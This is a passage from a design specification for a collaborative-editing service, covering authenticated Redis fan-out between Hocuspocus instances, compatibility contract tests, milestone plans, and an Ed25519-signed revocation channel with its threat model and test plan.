2. for each open document: `SYNC_REQUEST` + `AWARENESS_QUERY`, then publish own awareness;
3. two-way delta as above;
4. retry with backoff (100 ms × 2ⁿ, at most 5 s) while connected.

**Anti-entropy:** every 60 s per open document, send `SYNC_REQUEST` with the state vector. This
heals silent losses (a dropped subscriber connection, refusals as `stale`, overflowed buffers).

**Delta versus full resync:** delta is as safe as full.
- `Y.encodeStateAsUpdate(doc, sv)` includes every struct beyond the state vector **and the whole
  delete set**, so deletions are never missed.
- A state vector counts only integrated structs: pending structs aren't claimed, so nothing is
  skipped.
- The prototype's full-state push after a reconnect is replaced by the two-way delta.
- A full resync stays the fallback after 3 failed delta rounds for a document (an empty state
  vector).

### 6.6 Schema

**No schema change** is needed for any of this. If one becomes necessary, work stops and the
reason is presented before a migration is written.

---

## 7. Hocuspocus compatibility

### 7.1 Internals relied upon [Verified in 4.10.0]

| # | Behaviour | Where | Why it matters |
|---|---|---|---|
| H1 | `isTransactionOrigin` / `shouldSkipStoreHooks`: `local` with `skipStoreHooks: true` skips scheduling; `connection` doesn't skip | lines 57–67 | remote store delay; normal stores |
| H2 | `handleDocumentUpdate` calls `onChange` (with `transactionOrigin`) **before** the skip check. The `onChange` chain is **neither awaited nor caught**: the store is scheduled while it is still pending (verified in M2a) | lines 1530–1559, 1730 | we see remote changes in `onChange` and must not republish them; **the fan-out's `onChange` must never reject** (it would be an unhandled rejection) |
| H3 | `Document.handleUpdate` relays every update to local connections, whatever the origin | line 764 | remote content reaches local clients |
| H4 | `onUpdate` → `handleDocumentUpdate` is attached after `onLoadDocument`; `afterLoadDocument` runs after it | lines 1619–1630 | buffering during load; catch-up in `afterLoadDocument` |
| H5 | Connections are created only after `createDocument` (including `afterLoadDocument`) resolves | lines 928–929, 1564–1580 | the first sync includes catch-up |
| H6 | `awareness.on('update')` → `onAwarenessUpdate` with `transactionOrigin` | lines 1679–1690 | don't republish remote presence |
| H7 | `Document.handleAwarenessUpdate` treats `{source:'redis'}` as another instance's states (ownership released) | lines 701–720 | remote presence relayed to local clients correctly |
| H8 | `instance.storeDocumentHooks(document, payload)` is public, debounced per document | line 1693 | the remote store delay |
| H9 | `hooks()` logs and rethrows; `beforeBroadcastStateless` is called without await | lines 1652–1658, 1730–1740 | our hooks never reject; we never implement that hook |
| H10 | Extensions sorted by priority (desc), stable for ties, at configure time | lines 1404–1410 | order: access control, fan-out (1000), Presence (900), Persistence (500) |
| H11 | `instance.documents` (open documents) and `afterUnloadDocument` after removal | lines 1574, 1749–1776 | subscribe and unsubscribe lifetime |
| H12 | `Y.encodeStateAsUpdate(doc, sv)` includes the whole delete set; `Y.mergeUpdates`; y-protocols `applyAwarenessUpdate` clock rules | yjs 13.6.x, y-protocols 1.0.x | delta catch-up, coalescing |

### 7.2 Supported versions [Approved — D3, 2026-12-15]

- `@hocuspocus/server`: **`~4.10.0`** (≥4.10.0 <4.11.0). Today it is `^4.10.0`. Narrowing the range
  in M2a is a `package.json` change, not a new dependency.
- `yjs` `~13.6.8` and `y-protocols` `~1.0.6`: unchanged in practice; the lockfile pins exact
  versions.
- A minor upgrade of Hocuspocus (4.11+) requires running the contract suite (§7.3) and updating
  the verified-version constant in the same change.

### 7.3 Contract tests: they fail if an upgrade changes these internals

They are in `apps/collab/test/hocuspocus-contract.test.ts` (M2a; with the unit tests, since they need no Postgres or Redis) and run against bare
Hocuspocus plus a probe extension, without fan-out:

1. **H1:** a `local` origin with `skipStoreHooks:true` → no `onStoreDocument`; without it → one;
   `connection` → one.
2. **H2:** `onChange` receives the exact origin object for all three.
3. **H3:** an update applied with each origin reaches a connected client.
4. **H4:** an update applied inside `onLoadDocument` doesn't fire `onChange`; one in
   `afterLoadDocument` does.
5. **H5:** a client's first sync message arrives only after a deliberately slow
   `afterLoadDocument` finishes, and contains what it applied.
6. **H6/H7:** an awareness update with `{source:'redis'}` reaches a client and `onAwarenessUpdate`
   sees that origin.
7. **H8:** `storeDocumentHooks` exists and debounces (two calls → one store).
8. **H9:** a rejecting `beforeBroadcastStateless` produces an unhandled rejection, which proves the
   hazard is still there. A static test asserts the fan-out extension has no such method.
9. **H10:** the hook order of a recorded `onChange` matches priorities.
10. **Version guard:** the installed `@hocuspocus/server` version equals `VERIFIED_HOCUSPOCUS =
    '4.10.x'`; otherwise the test fails with "re-verify the contract".

### 7.4 How validation, persistence and broadcast stay consistent

| Path | Validation | Applied by | Relayed to local clients | Published to peers | Stored | Acknowledged |
|---|---|---|---|---|---|---|
| Client write | access control + `validateUpdate` | access control (`connection` origin) | H3 | yes (`onChange`) | Hocuspocus debounce → Persistence | this instance's commit |
| Remote `UPDATE` / diff | MAC … `validateUpdate` (§2.7, §4.3) | fan-out (`FANOUT_REMOTE`) | H3 | **no** (origin check) | remote delay → Persistence | n/a (no client of ours wrote it) |
| Loaded from DB | stored earlier | Persistence (`LOADED`) | at sync | no | no | `durable` on connect |

One Yjs document per instance is the single integration point: validation precedes every apply,
and every apply is visible to Persistence's listener.

---

## 8. M2 readiness

### 8.1 Components (all under `apps/collab/src/fanout/`, wired in `app.ts` only when `COLLAB_FANOUT=on`)

| Module | Responsibility | Pure? |
|---|---|---|
| `keys.ts` | parse and validate secrets, HKDF, key ids, keyring | yes |
| `envelope.ts` | encode and decode v1 envelopes with limits; MAC sign and verify | yes |
| `replay.ts` | per-sender `seq` and freshness tracking, expiry | yes |
| `remote-content.ts` | `validateUpdate` wrapper, deferral queue, quarantine | mostly |
| `catch-up.ts` | `SYNC_REQUEST` / `SYNC_REPLY` state machine, anti-entropy timer | no |
| `fanout.ts` | the Hocuspocus `Extension`: hooks, load buffering, coalesced publish, receive pipeline, remote store scheduling, heartbeat, metrics | no |
| `config.ts` (existing) | new variables and startup validation (§3.3) | — |
| `metrics.ts` (existing) | `fanout_*` counters and gauges | — |

### 8.2 Message flow: an edit on instance A reaches a client on instance B

```mermaid
sequenceDiagram
    autonumber
    participant C1 as Client 1 (on A)
    participant A as Collab A
    participant R as Redis
    participant B as Collab B
    participant C2 as Client 2 (on B)
    participant DB as Postgres

    Note over A,B: Both opened the document: SUBSCRIBE before DB load, SYNC_REQUEST / SYNC_REPLY catch-up
    C1->>A: Yjs update (websocket)
    A->>A: access control: session, lease, validateUpdate → apply (origin connection)
    A-->>C1: sync status ok
    A->>A: onChange → merge this turn's updates
    A->>R: PUBLISH fanout:v1:room  UPDATE(seq n, HMAC)
    R->>B: message
    B->>B: size → header → key → MAC → fresh → seq → room → payload
    B->>B: validateUpdate (defer if unknown-parent) → apply (origin FANOUT_REMOTE)
    B-->>C2: relayed update (H3)
    par A stores its client's edit
        A->>DB: append (debounce 0.5–2 s), COMMIT
        A-->>C1: persisted (snapshot, state vector) → "Saved"
    and B stores what it holds
        B->>DB: append (remote delay 2 s), COMMIT
        B-->>C2: persisted (covers nothing C2 wrote; harmless)
    end
    C1->>A: awareness (cursor)
    A->>A: Presence stamps user.id
    A->>R: PUBLISH AWARENESS(own client ids only, HMAC)
    R->>B: message
    B->>B: verify → shape and ownership checks → apply (origin redis)
    B-->>C2: presence of user 1
```

### 8.3 Failure handling: A crashes before committing; Redis drops B's subscription

```mermaid
sequenceDiagram
    autonumber
    participant C1 as Client 1
    participant A as Collab A
    participant R as Redis
    participant B as Collab B
    participant DB as Postgres

    C1->>A: update U (unacknowledged)
    A->>R: PUBLISH UPDATE(U)
    R->>B: UPDATE(U) → validated, applied, queued for store (2 s)
    A--xA: crash before COMMIT
    C1--xA: socket closed
    C1->>B: reconnect (jittered backoff), resend U
    B-->>C1: durable (on connect: may not cover U yet)
    B->>DB: remote-delay store of U, COMMIT
    B-->>C1: persisted covering U → "Saved"

    Note over R,B: later: Redis disconnects B (slow subscriber or outage)
    R--xB: subscription lost
    B->>B: keeps serving its clients, stores their edits; publish failures counted
    R->>B: ready again
    B->>R: re-SUBSCRIBE all open rooms (await acks)
    B->>R: SYNC_REQUEST(sv_B) per room
    R->>A: (A restarted, has the room open)
    A->>R: SYNC_REPLY(target B, diff = state since sv_B, sv_A)
    R->>B: diff → validated, applied
    B->>R: SYNC_REPLY(target A, what A lacks)
    Note over A,B: converged; anti-entropy every 60 s catches anything still missed
```

### 8.4 M2 breakdown, revision 2 (replaces the plan draft's single M2)

Each sub-milestone is reviewed and committed separately, and the existing suites stay green with
fan-out **off**. None needs a schema change or a new dependency.

#### 8.4.1 Dependencies, reassessed

```mermaid
flowchart LR
    M2a["M2a<br/>Hocuspocus contract<br/>+ ~4.10.0 pin"]
    M2b["M2b<br/>fan-out protocol core<br/>(pure modules)"]
    M2r["M2r<br/>authenticated revocation<br/>channel (backend + collab)"]
    M2c["M2c<br/>content fan-out<br/>+ re-validation (D2)"]
    M2d["M2d<br/>recovery, rotation,<br/>key mismatch"]
    M3["M3 presence"]
    M5["M5 load: D4 value"]
    PR(["multi-instance<br/>production-ready"])
    M2a --> M2c
    M2b --> M2c
    M2b -. "shares replay window,<br/>config + metrics patterns" .-> M2r
    M2c --> M2d
    M2d --> M3
    M2c --> M5
    M2r --> PR
    M2d --> PR
    M3 --> PR
    M5 --> PR
```

| Milestone | Needs | Why |
|---|---|---|
| M2a | — | tests only, plus the version range |
| M2b | — (M2a first by convention) | pure modules, no Hocuspocus |
| **M2r** | M2b, for the shared sequence/freshness window and the config/metrics helpers only | independent of fan-out. It fixes a gap that exists today with **one** instance too |
| M2c | M2a (internals proven), M2b (envelope) | — |
| M2d | M2c | recovery acts on a working fan-out |
| Production-ready multi-instance | M2c, M2d, **M2r**, M3, M4, the M5 measurements, D9 deployment requirements: **Redis ACLs (required, owner 2026-12-15)** and NTP on every host | owner condition on D8; §14.4 |

**Proposed order: M2a → M2b → M2r → M2c → M2d.**
- **M2r before M2c:** it closes an existing security gap sooner, and it is smaller. M2c's
  "revocation on both instances" tests then run against the signed channel instead of being
  written twice.
- **Parallel option:** M2r and M2c could run in parallel (they touch different files). M2r is
  the only one that changes the backend.

#### M2a: Hocuspocus contract and version pin
- **Scope:** the §7.3 contract tests (H1–H10 plus the version guard); `@hocuspocus/server`
  range `^4.10.0` → `~4.10.0` (lockfile unchanged: 4.10.0 stays installed). No behaviour change.
- **Files:** `apps/collab/package.json` (range only),
  `apps/collab/test/hocuspocus-contract.test.ts`.
- **Acceptance:**
  1. All 10 contract tests pass on 4.10.0.
  2. Each test is shown to fail against a deliberately inverted expectation (recorded in the
     report).
  3. The whole collab suite is unchanged and green.
  4. `pnpm install --frozen-lockfile` succeeds.

#### M2b: Fan-out protocol core (pure)
- **Scope:**
  - `fanout/keys.ts`, `fanout/envelope.ts`, `fanout/replay.ts`;
  - config variables (§3.1) with startup validation (§3.3);
  - fan-out `off` by default; nothing is wired into `app.ts`.
- **Tests:**
  - every envelope field rule and every refusal reason of §2.7 steps 1–9;
  - HKDF and key-id known-answer vectors;
  - MAC over channel + envelope; wrong channel refused;
  - `timingSafeEqual` used (static check);
  - replay window: equal or lower `seq` refused; gaps allowed; idle expiry; `stale` at ±30 s;
  - fuzz test, ≥100k random and mutated valid envelopes: no exception escapes;
  - startup-validation matrix (§3.3): every rule refuses, error messages carry no value;
  - secret-never-logged test (§3.6).
- **Acceptance:**
  1. 100 % branch coverage of the three modules.
  2. Mutation checks: skip the MAC check, skip the channel binding, accept equal `seq`, skip the
     size check, skip the key-length rule → each makes at least one test fail.
  3. Existing suites unchanged.

#### M2r: Authenticated revocation channel (new; §12)
- **Scope:**
  - **backend:** `RevocationPublisher` (envelope, `seq`, signing, ordered publish, `DOCUMENT`
    chunking), signing-key configuration with startup validation;
  - **collab:** a verification step in `RevocationSubscriber` before `onEvent`;
    `AccessControl.onHeartbeat` coverage and hole rules (§12.6); verify-key configuration;
    metrics;
  - shared known-answer vectors.
- **Tests:** R1–R12 and B1–B7 (§12.8).
- **Acceptance:**
  1. A forged, replayed or tampered heartbeat never extends the trusted window. With real
     heartbeats stopped, the channel is untrusted within `COLLAB_WRITE_LEASE_MS`, and a revoked
     editor's write is refused after a backend check (R2, R3).
  2. Forged or malformed messages cause 0 backend calls (R5).
  3. A dropped signed event is detected and every room re-checked (R7).
  4. All existing `redis-outage` and revocation tests pass with signing on (R8).
  5. Backend `mvnw verify` and the e2e suite stay green.
  6. Mutation checks listed in §12.8 fail tests.

#### M2c: Fan-out for content
- **Scope:** `fanout/fanout.ts` and `fanout/remote-content.ts`:
  - publish and receive `UPDATE`;
  - load buffering;
  - initial catch-up;
  - remote-store scheduling (D4, configurable);
  - re-validation with deferral, quarantine and resource limits (D2, §4.3);
  - wiring behind `COLLAB_FANOUT`;
  - the multi-instance test harness, built from the M1 spike's harness.
- **Tests (2 and 3 instances):**
  - the M1 scenarios ported: convergence, restart, forged, replay, revocation on both instances
    (with the signed revocation channel from M2r);
  - an instance that only receives stores within the remote delay, at delays 0, 2 000 and
    10 000 ms;
  - a client moving between instances is acknowledged;
  - **V1–V6 (§4.3.3):** out-of-order, concurrent, duplicated, memory and CPU exhaustion, and
    invalid content never applied, stored or broadcast;
  - a key-holding attacker's schema-invalid update → refused, sender quarantined, nothing stored;
  - the existing `consistency` scenarios parameterised with two instances;
  - a baseline recording of rows per edit and validation time (input for M5).
- **Acceptance:**
  1. Every acknowledged update is in the database in every run.
  2. No `unknown-parent` refusal ever reaches a client.
  3. Deferral memory never above its caps.
  4. Unhandled-rejection / uncaught-exception tripwire at 0.
  5. Mutation checks: skip remote validation, apply deferred updates without re-validation,
     republish remote updates, drop the size cap → each makes a test fail.

#### M2d: Recovery and operations
- **Scope:**
  - reconnect two-way delta;
  - anti-entropy;
  - control-channel heartbeat;
  - key-mismatch detection and `/health` (D6);
  - rotation (D5);
  - metrics.
- **Tests:**
  - Redis cut and blackholed on one instance (existing `RedisProxy`), convergence after restore;
  - a slow-subscriber disconnect simulation;
  - the rotation procedure's 3 steps, with live editing throughout and no disconnects except the
    restarted instance's;
  - mismatched keys → health `key-mismatch`, logs without secrets, no data loss, convergence once
    fixed;
  - anti-entropy heals a dropped message;
  - delta catch-up equals full-state catch-up (property test over random histories with
    deletions).
- **Acceptance:**
  1. Convergence within 5 s of recovery in the harness (informal; M5 sets the target).
  2. No crash in any fault test.
  3. Rotation causes no disconnect outside the restarted instance.

Cross-instance presence ownership and `INSTANCE_LEAVING` → M3 (unchanged). Client notice → M4.
Load figures and the D4 production value → M5.

### 8.5 Risks still untested after M2

1. Write amplification and validation cost at production settings and load (M5).
2. Real process kills across OS processes, and more than 3 instances (M4/M5).
3. Redis Cluster or managed Redis specifics (Phase 11).
4. Clock skew larger than 30 s between hosts (needs NTP; monitored through a skew metric).
5. Cross-instance presence edge cases (M3).
6. Browsers on different instances (M7).
7. Several **backend** instances publishing revocations: today a change of `instance` counts as
   a gap, so two backends would cause constant re-checks. That needs per-instance tracking. It is
   a Phase 11 requirement, recorded in §12.9.
8. Revocation key rotation in a real deployment: tested only in the harness (M2r).
9. The D4 delay's production value (M5).

---

## 9. What changes from the M1 prototype

| Prototype | Specification |
|---|---|
| 26-byte header, zero-filled target in the body | full envelope with magic, key id, `seq`, explicit room and payload lengths |
| HMAC over header and body | domain tag + channel binding |
| no replay state | `seq` per sender + freshness |
| remote content trusted after the MAC | re-validated, with deferral, quarantine and resource limits (§4.3) |
| `skipStoreHooks: false` (local debounce) | remote store delay (2 s) |
| full-state push after reconnect | two-way delta + anti-entropy |
| awareness republished as received | only own connections' states; ownership rules |
| no load buffering | buffer during load, apply in `afterLoadDocument` |
| one secret | active + accepted keys, rotation, mismatch detection |

## 10. Readiness (revision 2)

| Milestone | Decisions it needs | State |
|---|---|---|
| M2a | D3 ✔, D7 ✔ | Ready once the owner approves the revised plan |
| M2b | D1 ✔, D5 ✔, D7 ✔ | Ready once the owner approves the revised plan |
| M2r | D8 (owner: required) ✔; **D8a–D8d open** | Not ready: needs D8a–D8d |
| M2c | D2 ✔ (conditions in §4.3), D4 ✔ (provisional), **D10 open** | Waits (owner: not yet) |
| M2d | D6 ✔ | Implemented 2026-12-16 (§16), awaiting review |

No schema change and no new dependency is required by any part. Ed25519 is built into JDK 21 and
Node 22.

## 11. Decisions

### 11.1 Recorded (owner, 2026-12-15)

| # | Decision | Status |
|---|---|---|
| D1 | HMAC-SHA256 with HKDF-derived keys and key ids for fan-out | **Approved** |
| D2 | Re-validate remote content on receipt | **Approved with conditions:** validate before state is affected; bounded, time-limited buffering of `unknown-parent`; catch-up when needed; invalid updates never applied, stored or broadcast; tests for out-of-order, concurrent and duplicated updates; no memory or CPU exhaustion (§4.3.1–4.3.3) |
| D3 | `@hocuspocus/server` `~4.10.0` + contract tests | **Approved** |
| D4 | 2 s remote store delay | **Approved provisionally** as the initial value only. Configurable. M5 measures write amplification, save latency, memory, compaction and crash recovery, and the value is adjusted from the results (§6.3) |
| D5 | Secret validation, secure configuration, accepted-key rotation | **Approved** |
| D6 | Mismatched secrets → degraded state, not a crash | **Approved** |
| D7 | Split M2 into M2a–M2d | **Approved**. Revision 2 adds M2r (D8) |
| D8 | Revocation channel authentication | **Changed by the owner:** in Phase 5, not Phase 11. Authenticated heartbeats and events, replay protection, rejection of forged and malformed messages, tests for forged heartbeats, Redis outages and missed events. Coordinated with the existing heartbeat and fallback. Must be done and tested before multi-instance is production-ready (§12) |
| D9 | No fan-out encryption in M2 | **Approved.** Private networking and Redis TLS are **required for production** (Phase 11 deployment gate) |

### 11.2 Open: awaiting owner approval

| # | Decision | Recommendation |
|---|---|---|
| D8a | Revocation signature scheme | **Ed25519**: the backend signs with a private key; collab instances hold only public keys (§12.2). Alternative: HMAC-SHA256 with a new shared secret |
| D8b | Development and test keys | A fixed **development-only** Ed25519 key pair in code (like `DEV_SERVICE_TOKEN`), refused at startup in production by both backend and collab. Tests always run with signing **on** |
| D8c | Heartbeat timing rules | Heartbeat accepted only if at most **1.5 s** old and no more than **1 s** in the future. Coverage counts from `min(receive time, sentAt)`. NTP is required on backend and collab hosts (§12.6) |
| D8d | Rollout | **No "accept unsigned" mode**, in any environment. Deploy collab and backend together; collab first is safe (degraded mode until signed heartbeats arrive) |
| D10 | Milestone order | M2a → M2b → **M2r** → M2c → M2d (M2r may run in parallel with M2c). M2r adds a backend change to Phase 5 M2 (the plan draft said "backend: none") |

---

## 12. Authenticated revocation channel (M2r) [Proposed: D8a–D8d]

### 12.1 What exists today [Verified]

| Component | Behaviour |
|---|---|
| **Backend** `RevocationPublisher` | Publishes JSON on `collab:revocations` **after commit**: scopes DOCUMENT, GRANT, MEMBER, WORKSPACE, SESSION and USER. A failed publish isn't retried; `failures` is incremented |
| **Backend** `RevocationHeartbeat` | Every 1 s (`COLLAB_HEARTBEAT_INTERVAL`), on its own thread, publishes `{"scope":"HEARTBEAT","instance":<uuid per start>,"failures":n}` |
| **Collab** `RevocationSubscriber` | Parses with zod. An **unknown or unparsable message → `onEvent(null)` → every room re-checked, fail-closed**. A reconnect triggers `onResync`; a close triggers `onLost` |
| **Collab** `AccessControl` | A heartbeat sets `heartbeatAt = receive time`. Any of the following is a *gap*, which re-checks every room (fail-open): the first heartbeat, a new `instance`, a changed `failures`, or more than one lease (`COLLAB_WRITE_LEASE_MS`, 3 s) since the last heartbeat. A write is applied only if the connection is *known good* within the lease: its last check, or the last heartbeat with no gap since. Otherwise a fail-closed backend check comes first. Readers are re-checked every 10 s while the channel is untrusted, and everyone every 60 s |

**Weaknesses (all exploitable by anything that can publish on Redis):**
- **W1, forged heartbeat:** the instance id and `failures` are visible to any subscriber, so a
  copied heartbeat is indistinguishable from a real one.
  - If real messages are suppressed, or the backend can't reach Redis while the attacker can,
    forged heartbeats keep the channel *trusted* and every connection *known good*.
  - So a revoked editor's writes keep being applied until the 60 s periodic re-check, instead
    of at most 3 s after the revocation.
  - This is the concern the owner raised.
- **W2, amplification:** one forged unparsable message re-checks **every** room against the
  backend, fail-closed. A flood turns into backend load.
- **W3, replay:** captured heartbeats can be replayed. Nothing ties them to a time or position.
- **W4, silent loss:** a message lost in transit between two heartbeats isn't detected. Only
  backend-side publish failures (`failures`) and gaps longer than the lease are.

### 12.2 Scheme [Proposed: D8a]

**Ed25519 signatures. The backend holds the private key; collab instances hold only public
keys.**

| | Ed25519 (recommended) | HMAC-SHA256, shared secret |
|---|---|---|
| Who can create trusted heartbeats | the backend only | the backend **and every collab instance** |
| A leaked collab configuration or a compromised collab instance | can't forge revocation trust | can blind revocation enforcement for every collab instance |
| Secret material on collab hosts | none (public keys) | one more secret |
| Cost | ~50 µs to sign, ~100 µs to verify; ~1 message per second plus events | ~2 µs |
| Built in | JDK 21 `Signature.getInstance("Ed25519")`; Node `crypto.verify(null, …)` | both |

This channel has **one** authority (the backend) and many verifiers (collab), which is exactly
what asymmetric signatures are for. That differs from fan-out, where every instance is both
sender and receiver (D1). Ed25519 signatures are deterministic, so known-answer vectors can be
shared between the Java and TypeScript tests.

### 12.3 Wire format v1

The message stays text, so the backend keeps using `StringRedisTemplate`. It has four parts
separated by dots:

```
SSRV1.<keyId>.<payload>.<signature>

keyId     = base64url(first 8 bytes of SHA-256(SPKI DER of the public key))
payload   = base64url(UTF-8 JSON, below)
signature = base64url(Ed25519(private key, signingInput))
signingInput = "syncspace-revocation-v1" 0x00 "collab:revocations" 0x00 keyId "." payload   (ASCII)
```

The signature covers the exact bytes sent, so no JSON canonicalisation is needed. Payload:

```json
{ "v": 1, "instance": "<uuid, new per backend start>", "seq": 42, "sentAt": 1765800000000,
  "event": { "scope": "GRANT", "workspaceId": "…", "documentId": "…", "userId": "…" } }
```

**Payload rules:**
- `event` is the existing event object, unchanged (`HEARTBEAT` keeps `instance` and `failures`).
- `seq` starts at 1 per backend instance and grows by 1 for **every** message, events and
  heartbeats alike.
- Size limit: 64 KiB per message. The backend splits `DOCUMENT` events into chunks of at most 500
  document ids.

### 12.4 Backend changes

**Ordered publishing.**
- Every message, event or heartbeat, gets its `seq` and is published **under one lock**, on the
  shared Lettuce connection (Spring Data Redis's default `shareNativeConnection=true`). So Redis
  receives messages in `seq` order.
- A backend test proves the ordering with 32 concurrent publishers (B2).
- The lock is held only for signing and the asynchronous send call. Heartbeats keep their own
  thread.

**Failures.**
- A publish or signing failure leaves a **hole** in `seq`, increments `failures` (kept for
  compatibility and logs), and never affects the committed business transaction. That's the
  existing `afterCommit` behaviour.

**Configuration.**
- `SYNCSPACE_REVOCATION_SIGNING_KEY`: a PKCS#8 Ed25519 private key, base64, from the secret store.
- In production, startup fails if the key is missing, malformed, not Ed25519, or the development
  key (D8b).
- Logs show only the key id. The existing warning that prints the failed event's JSON stays: it
  contains ids only, never key material.

### 12.5 Collab verification (before anything reaches `AccessControl`)

These run in order, in one synchronous `try/catch`:

1. **Size** ≤ 64 KiB → otherwise `oversize`.
2. **Shape:** exactly 4 dot-separated parts, prefix `SSRV1` → otherwise `malformed` /
   `unsupported-version`.
3. **Key:** `keyId` is in `COLLAB_REVOCATION_VERIFY_KEYS` → otherwise `unknown-key`.
4. **Signature:** Ed25519 over the exact signing input → otherwise `bad-signature`.
5. **Payload:** base64url → JSON → strict zod schema (`v === 1`, UUID `instance`, safe-integer
   `seq` ≥ 1, integer `sentAt`) → otherwise `malformed`.
6. **Freshness:** events within ±30 s. Heartbeats: `now − sentAt ≤ 1 500 ms` and
   `sentAt − now ≤ 1 000 ms` (D8c) → otherwise `stale`.
7. **Order:** per backend `instance`, `seq` must be greater than the last accepted → otherwise
   `replay`. `seq` more than last + 1 is a **hole** (§12.6).
8. **Dispatch:** a known event → `onEvent(event)`. An **authenticated** message whose `event`
   doesn't parse (a newer backend) → `onEvent(null)`: re-check all rooms, as today. That's safe
   under version skew because only the backend can produce it.

**Messages refused at any step:**
- are dropped and counted in `revocation_rejected_total{reason}`;
- are logged at most once a minute per reason;
- **never** trigger a re-check (removes W2);
- **never** count as a heartbeat (removes W1 and W3).

### 12.6 Coordination with the heartbeat and fallback (`AccessControl`)

The existing lease and fallback stay as they are. Only what *feeds* them changes:

| Rule | Today | Revision |
|---|---|---|
| What counts as a heartbeat | any message that parses | only a verified, fresh, in-order signed heartbeat |
| Coverage time (`heartbeatAt`) | receive time | `min(receive time, sentAt)`. A heartbeat proves only events published **before it was sent**. Holding it back can't move coverage past the moment the backend sent it |
| Gap (re-check all, fail-open; coverage restarts) | first heartbeat, new `instance`, changed `failures`, silence > lease | the same, **plus** any `seq` hole, whether noticed on an event or on a heartbeat |
| Event hole | not detectable | noticed immediately, without waiting for the next heartbeat |
| Forged, malformed or unauthenticated messages | could refresh trust (W1) or re-check everything (W2) | dropped; nothing changes |
| Redis down, half-open or reconnecting | `onLost` / `onResync` → gap; degraded mode | unchanged |
| Backend can't sign or publish | `failures` changes → gap | unchanged, plus a `seq` hole |

**Guarantee, restated:** a revoked editor's write is never applied later than
`COLLAB_WRITE_LEASE_MS` **+ 1 s** (the allowed forward clock skew) after the revocation is
published, and never acknowledged. This holds with forged, replayed, delayed or dropped messages
on Redis, and when Redis is down.
- Without forward skew, the bound is the existing `COLLAB_WRITE_LEASE_MS`.
- With clocks in sync, `min(receive, sentAt)` is never later than today's receive-time rule, so
  the change is never weaker than today.

**Clock dependency (D8c):**
- NTP is required.
- A metric `revocation_clock_skew_ms` reports the observed difference.
- Constant `stale` refusals for heartbeats show up as an untrusted channel (degraded mode, extra
  backend checks), which is safe.

### 12.7 Keys and rotation

**Configuration:**
- **Backend:** one signing key (`SYNCSPACE_REVOCATION_SIGNING_KEY`).
- **Collab:** `COLLAB_REVOCATION_VERIFY_KEYS`, 1–2 SPKI public keys in base64, comma-separated.
- **Collab startup refuses:** none given in production, the development key in production, a
  malformed or non-Ed25519 key, more than 2 keys, or a duplicate.

**Rotation:**
1. Add the new public key to every collab instance (rolling restart; each restart moves only
   that instance's users).
2. Switch the backend to the new private key (backend restart: a new `instance`, which is a gap,
   already handled).
3. Remove the old public key.

**Any mismatch** (a step done out of order, a typo):
- signed heartbeats fail verification, so the channel becomes **untrusted** and the existing
  degraded mode applies: writes need a backend check per lease, readers are re-checked every
  10 s, nobody is disconnected;
- an alert fires (`revocation_key_mismatch`; the logged key ids show which is wrong);
- it is safe by construction: a mistake costs backend requests, never enforcement.

**Rollout (D8d):** there is no "accept unsigned" mode.
- A collab instance deployed before the backend sees no valid heartbeats → degraded mode, safe.
- A backend deployed first → old collab instances can't parse `SSRV1…` → `onEvent(null)`, which
  re-checks everything on every message. That's safe but heavy, so collab goes first or both
  deploy together.

### 12.8 Tests

**Collab:** a new `revocation-auth.test.ts`, plus `redis-outage.test.ts` with signing on. They use
real Redis, `RedisProxy`, the fake backend and a test signer.

| # | Test |
|---|---|
| R1 | Unsigned (today's format), unknown key, flipped bit in payload, signature bytes, key id; signature made for another channel; truncated messages → all refused, counted, `onHeartbeat` never called |
| **R2** | **Forged heartbeats can't extend trust.** Real heartbeats stop (the fake backend stops publishing; separately, the backend's path to Redis is cut). An attacker publishes heartbeats every 200 ms, copying `instance`, `failures`, next `seq` and a fresh `sentAt`, unsigned or wrongly signed. A GRANT revocation is then published, or suppressed. **Then:** `channelTrusted()` turns false within the lease; the revoked editor's next write waits for a backend authorize call (asserted on the fake backend), is refused and not acknowledged; other editors keep writing after their checks |
| **R3** | **Replay can't extend trust.** Capture real signed heartbeats, stop the real ones, replay the captured bytes (in order, reversed, and with a delay under 1.5 s) → refused (`replay`/`stale`). Same outcome as R2 |
| R4 | **Delayed real heartbeat.** A real heartbeat held back 1.2 s and then delivered → accepted, but coverage = `sentAt`. Revoked writes are refused by `revocation + lease` (exact bound asserted) |
| R5 | **No amplification.** 10 000 forged or garbage messages → 0 backend authorize calls, 0 re-checks, process alive, ≤ 1 log line per reason per minute |
| R6 | An authenticated message with an unknown `event` scope → every room re-checked (version-skew safety) |
| **R7** | **Missed event.** The proxy drops exactly one signed GRANT event between heartbeats → a hole is detected at the next message; every room is re-checked; the revoked editor is closed or made read-only within the lease; the next heartbeat doesn't restore coverage for connections not yet re-checked |
| **R8** | **Redis outages, signing on.** All existing `redis-outage` scenarios: half-open Redis, Redis down, Redis + backend down, backend failed to publish, backend restart, re-check after outage, degraded interval. Plus: a revocation published **during** the outage (lost) → after reconnect, the revoked editor is refused before heartbeats are trusted again |
| R9 | Clock: heartbeat 1.6 s old or 1.1 s in the future → `stale`; channel untrusted → degraded mode, no disconnects |
| R10 | Rotation: the 3 steps with live editing → never untrusted during correct steps. Wrong order → degraded mode + `revocation_key_mismatch`, no disconnects, recovery after the fix |
| R11 | Fuzz: ≥100k random and mutated signed messages → no exception escapes; tripwire 0 |
| R12 | Startup-validation matrix (§12.7); private-key and key-material never logged (verify keys are public, but only key ids are logged anyway) |

**Backend (JUnit, real Redis as today):**

| # | Test |
|---|---|
| B1 | Signer output matches shared known-answer vectors (one file, `docs/` or a shared test-resources path, read by both suites) |
| B2 | 32 threads × 200 events + heartbeats → `seq` strictly increasing **in arrival order** at a subscriber, no duplicates |
| B3 | A publish failure → a `seq` hole + `failures` incremented; the business transaction still commits |
| B4 | `DOCUMENT` events with 1 200 ids → 3 chunks, each ≤ 64 KiB, all signed |
| B5 | Production profile without a key, with the dev key, or a malformed key → startup fails; the message has no key material |
| B6 | Existing `DocumentRevocationIntegrationTest` / `RevocationCapture` verify signatures and parse the signed format (no test removed or weakened) |
| B7 | Rolled-back transaction → nothing published, no `seq` consumed |

**Mutation checks** (each must make a test fail):
- skip signature verification;
- accept an equal `seq`;
- ignore holes;
- use receive time instead of `min(receive, sentAt)`;
- let refused messages call `onEvent(null)`;
- publish without the lock.

### 12.9 Out of scope, recorded

- **Several backend instances (Phase 11).** Today any change of `instance` is a gap, so two
  backends alternating heartbeats would cause permanent re-checks.
  - **Requirement for Phase 11:** per-instance `seq` and coverage tracking, and a list of
    expected backend instances or a lease per instance.
  - The format here already carries `instance` and `seq` per message, so no format change is
    needed.
